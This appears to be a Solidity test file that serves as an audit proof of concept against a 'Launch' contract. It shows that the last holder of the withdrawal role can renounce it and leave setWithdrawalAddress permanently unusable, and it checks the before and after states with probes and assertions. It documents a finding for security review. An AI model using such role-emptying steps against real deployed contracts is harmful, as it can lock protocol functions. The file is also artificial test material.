// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The withdrawal role member is set up by the protocol's normal initialize()
        // (WITHDRAWAL_ROLE granted to withdrawalAddress). No admin action is needed here.
        address withdrawalMember = testWithdrawalAddress;
        _attacker(withdrawalMember);

        bytes32 role = launch.WITHDRAWAL_ROLE();

        // Before: legitimate setWithdrawalAddress succeeds
        bytes memory dataBefore = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xBEEF));
        vm.prank(withdrawalMember);
        bool okBefore = _probe("setWithdrawalAddress", address(launch), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        // Attack: last withdrawal role member renounces, emptying the role
        vm.prank(withdrawalMember);
        launch.renounceRole(role, withdrawalMember);

        // After: fresh setWithdrawalAddress reverts (role is empty)
        bytes memory dataAfter = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xCAFE));
        vm.prank(withdrawalMember);
        bool okAfter = _probe("setWithdrawalAddress", address(launch), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }
}

